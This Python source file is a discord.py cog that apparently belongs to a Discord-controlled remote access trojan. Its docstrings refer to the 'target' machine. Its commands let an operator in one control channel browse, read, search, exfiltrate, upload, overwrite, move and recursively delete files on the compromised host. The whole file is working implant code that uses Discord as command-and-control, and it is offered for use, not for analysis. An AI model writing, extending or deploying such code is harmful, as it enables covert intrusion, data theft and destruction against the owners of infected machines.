"""
File Operations - Cross Platform
"""

import os
import shutil
import discord
from discord.ext import commands
from pathlib import Path

from core.platform_detect import PLATFORM
from core.utils import Utils

class FileCommands(commands.Cog):
    def __init__(self, bot, channel_id):
        self.bot = bot
        self.channel_id = channel_id
    
    def is_control_channel(self, ctx):
        return ctx.channel.id == self.channel_id
    
    @commands.command(name='cd', aliases=['chdir'])
    async def change_directory(self, ctx, *, path: str = "~"):
        """Change current directory"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            path = os.path.expanduser(path)
            os.chdir(path)
            await ctx.send(f"📁 `{os.getcwd()}`")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='pwd', aliases=['cwd'])
    async def print_directory(self, ctx):
        """Print current directory"""
        if not self.is_control_channel(ctx):
            return
        
        await ctx.send(f"📁 `{os.getcwd()}`")
    
    @commands.command(name='ls', aliases=['dir', 'list'])
    async def list_directory(self, ctx, path: str = "."):
        """List directory contents"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            path = os.path.expanduser(path)
            items = []
            
            for item in sorted(os.listdir(path)):
                full_path = os.path.join(path, item)
                try:
                    if os.path.isdir(full_path):
                        items.append(f"📁 {item}/")
                    else:
                        size = os.path.getsize(full_path)
                        items.append(f"📄 {item} ({Utils.format_size(size)})")
                except:
                    items.append(f"❓ {item}")
            
            output = "\n".join(items[:50])
            
            if len(output) > 1900:
                with open('listing.txt', 'w', encoding='utf-8') as f:
                    f.write("\n".join(items))
                await ctx.send(file=discord.File('listing.txt'))
                os.remove('listing.txt')
            else:
                await ctx.send(f"```\n{output if output else '[Empty directory]'}\n```")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='download', aliases=['dl', 'get'])
    async def download_file(self, ctx, *, filepath: str):
        """Download file from target"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            filepath = os.path.expanduser(filepath)
            
            if not os.path.exists(filepath):
                await ctx.send("❌ File not found")
                return
            
            file_size = os.path.getsize(filepath)
            max_size = 25 * 1024 * 1024  # 25MB
            
            if file_size > max_size:
                await ctx.send(f"❌ File too large: {Utils.format_size(file_size)} (max 25MB)")
                return
            
            await ctx.send(file=discord.File(filepath))
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='upload', aliases=['ul', 'put'])
    async def upload_file(self, ctx, save_path: str = None):
        """Upload file to target (attach file to message)"""
        if not self.is_control_channel(ctx):
            return
        
        if not ctx.message.attachments:
            await ctx.send("❌ Attach a file to upload")
            return
        
        try:
            attachment = ctx.message.attachments[0]
            
            if save_path is None:
                save_path = os.path.join(os.getcwd(), attachment.filename)
            else:
                save_path = os.path.expanduser(save_path)
            
            await attachment.save(save_path)
            await ctx.send(f"✅ Saved to `{save_path}`")
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='delete', aliases=['rm', 'del', 'remove'])
    async def delete_file(self, ctx, *, path: str):
        """Delete file or directory"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            path = os.path.expanduser(path)
            
            if os.path.isfile(path):
                os.remove(path)
                await ctx.send(f"✅ Deleted file: `{path}`")
            elif os.path.isdir(path):
                shutil.rmtree(path)
                await ctx.send(f"✅ Deleted directory: `{path}`")
            else:
                await ctx.send("❌ Path not found")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='cat', aliases=['read', 'type', 'view'])
    async def read_file(self, ctx, *, filepath: str):
        """Read text file contents"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            filepath = os.path.expanduser(filepath)
            
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
            
            if len(content) > 1900:
                with open('content.txt', 'w', encoding='utf-8') as f:
                    f.write(content)
                await ctx.send(file=discord.File('content.txt'))
                os.remove('content.txt')
            else:
                await ctx.send(f"```\n{content if content else '[Empty file]'}\n```")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='write', aliases=['echo'])
    async def write_file(self, ctx, filepath: str, *, content: str):
        """Write content to file"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            filepath = os.path.expanduser(filepath)
            
            with open(filepath, 'w', encoding='utf-8') as f:
                f.write(content)
            
            await ctx.send(f"✅ Written to `{filepath}`")
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='mkdir', aliases=['makedir'])
    async def make_directory(self, ctx, *, path: str):
        """Create directory"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            path = os.path.expanduser(path)
            os.makedirs(path, exist_ok=True)
            await ctx.send(f"✅ Created: `{path}`")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='copy', aliases=['cp'])
    async def copy_file(self, ctx, source: str, destination: str):
        """Copy file or directory"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            source = os.path.expanduser(source)
            destination = os.path.expanduser(destination)
            
            if os.path.isfile(source):
                shutil.copy2(source, destination)
            else:
                shutil.copytree(source, destination)
            
            await ctx.send(f"✅ Copied to `{destination}`")
            
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='move', aliases=['mv', 'rename'])
    async def move_file(self, ctx, source: str, destination: str):
        """Move or rename file"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            source = os.path.expanduser(source)
            destination = os.path.expanduser(destination)
            shutil.move(source, destination)
            await ctx.send(f"✅ Moved to `{destination}`")
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")
    
    @commands.command(name='search', aliases=['find'])
    async def search_files(self, ctx, pattern: str, path: str = "."):
        """Search for files matching pattern"""
        if not self.is_control_channel(ctx):
            return
        
        try:
            path = os.path.expanduser(path)
            matches = []
            
            for root, dirs, files in os.walk(path):
                for file in files:
                    if pattern.lower() in file.lower():
                        matches.append(os.path.join(root, file))
                        if len(matches) >= 50:
                            break
                if len(matches) >= 50:
                    break
            
            if matches:
                output = "\n".join(matches)
                if len(output) > 1900:
                    with open('search.txt', 'w', encoding='utf-8') as f:
                        f.write(output)
                    await ctx.send(file=discord.File('search.txt'))
                    os.remove('search.txt')
                else:
                    await ctx.send(f"```\n{output}\n```")
            else:
                await ctx.send("❌ No matches found")
                
        except Exception as e:
            await ctx.send(f"❌ Error: {str(e)}")

async def setup(bot, channel_id):
    await bot.add_cog(FileCommands(bot, channel_id))